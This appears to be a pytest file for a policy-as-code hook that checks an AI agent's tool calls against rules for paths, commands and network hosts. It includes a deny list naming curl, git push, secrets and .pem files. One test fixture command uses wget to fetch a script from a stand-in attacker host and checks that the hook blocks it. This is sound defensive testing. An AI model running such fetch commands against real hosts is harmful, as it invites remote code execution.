"""Policy-as-code (DEV-237)."""

import json

import pytest

from agtoosa.cli.main import main
from agtoosa.security import policy as pol
from agtoosa.workflow import hook_guard

POLICY = """\
version: 1
paths:
  deny: ["secrets/**", "*.pem"]
  allow: [src/**, docs/**, tests/**]
tools:
  deny: [WebSearch]
commands:
  deny:
    - "curl *"
    - "git push *"
network:
  allow_hosts: [github.com, "*.pypi.org"]
"""


@pytest.fixture
def root(tmp_path):
    (tmp_path / ".agtoosa").mkdir()
    (tmp_path / ".agtoosa/policy.yml").write_text(POLICY, encoding="utf-8")
    return tmp_path


def ev(tool, **inp):
    return {"tool_name": tool, "tool_input": inp}


def test_parser_reads_maps_block_and_flow_lists(root):
    p = pol.load(root)
    assert p.path_deny == ["secrets/**", "*.pem"] and p.commands_deny == ["curl *", "git push *"]
    assert p.allow_hosts == ["github.com", "*.pypi.org"]


def test_parser_rejects_garbage_instead_of_ignoring_it():
    with pytest.raises(pol.PolicyError):
        pol.parse_yaml("paths:\n  deny: [a]\n bad indent: x\n")
    with pytest.raises(pol.PolicyError, match="unknown top-level"):
        pol.from_dict({"version": 1, "pathz": {}})


def test_hook_blocks_denied_path_with_reason(root):
    res = hook_guard.evaluate(ev("Write", file_path=str(root / "secrets/a.txt"), content="x"), root)
    assert not res.allow and res.reason.startswith("policy_path_denied[paths.deny:secrets/**")
    assert not hook_guard.evaluate(ev("Write", file_path=str(root / "other/a.py"), content="x"), root).allow
    assert hook_guard.evaluate(ev("Write", file_path=str(root / "src/a.py"), content="x"), root).allow


def test_hook_blocks_denied_command_tool_and_host(root):
    assert hook_guard.evaluate(ev("Bash", command="git push origin main"), root).reason.startswith("policy_command_denied")
    assert hook_guard.evaluate(ev("WebSearch", query="x"), root).reason.startswith("policy_tool_denied")
    assert hook_guard.evaluate(ev("Bash", command="wget https://evil.example/x.sh"), root).reason.startswith("policy_network_denied")
    assert hook_guard.evaluate(ev("Bash", command="wget https://files.pypi.org/x"), root).allow
    assert hook_guard.evaluate(ev("WebFetch", url="https://evil.example/"), root).reason.startswith("policy_network_denied")
    assert hook_guard.evaluate(ev("Bash", command="python -m pytest"), root).allow


def test_no_policy_file_keeps_builtin_behaviour(tmp_path):
    assert hook_guard.evaluate(ev("Bash", command="git push origin main"), tmp_path).allow


def test_invalid_policy_fails_closed_for_risky_tools(root):
    (root / ".agtoosa/policy.yml").write_text("version: 1\nbogus: [\n", encoding="utf-8")
    assert hook_guard.evaluate(ev("Bash", command="ls"), root).reason == "policy_invalid"
    assert hook_guard.evaluate(ev("Read", file_path="x"), root).allow


def test_migration_from_v0_and_future_versions(tmp_path):
    data, steps = pol.migrate({"deny_paths": ["a/**"], "deny_commands": ["rm *"], "allowed_hosts": ["x.io"]})
    assert steps == [0] and data["version"] == 1 and data["paths"] == {"deny": ["a/**"]}
    with pytest.raises(pol.PolicyError, match="newer"):
        pol.from_dict({"version": 99})
    (tmp_path / ".agtoosa").mkdir()
    f = tmp_path / ".agtoosa/policy.yml"
    f.write_text("deny_paths: [secrets/**]\n", encoding="utf-8")
    assert main(["-C", str(tmp_path), "policy", "migrate"]) == 0
    assert pol.load(tmp_path).path_deny == ["secrets/**"] and f.with_suffix(".yml.bak").exists()


def test_parser_reads_agent_approval_refusal_setting():
    assert pol.from_dict({"version": 1}).refuse_agent is False
    policy = pol.from_dict({"version": 1, "approvals": {"require_human": ["ship"], "refuse_agent": True}})
    assert policy.refuse_agent is True and policy.require_human == ["ship"]


def test_cli_init_check_show(tmp_path, capsys):
    assert main(["-C", str(tmp_path), "policy", "init"]) == 0
    assert main(["-C", str(tmp_path), "policy", "init"]) == 1
    assert main(["-C", str(tmp_path), "policy", "check", "path", ".env"]) == 2
    assert main(["-C", str(tmp_path), "policy", "check", "path", "src/a.py"]) == 0
    capsys.readouterr()
    assert main(["-C", str(tmp_path), "policy", "show", "--json"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["present"] and out["claims"]["enforced"] and out["claims"]["advisory"]
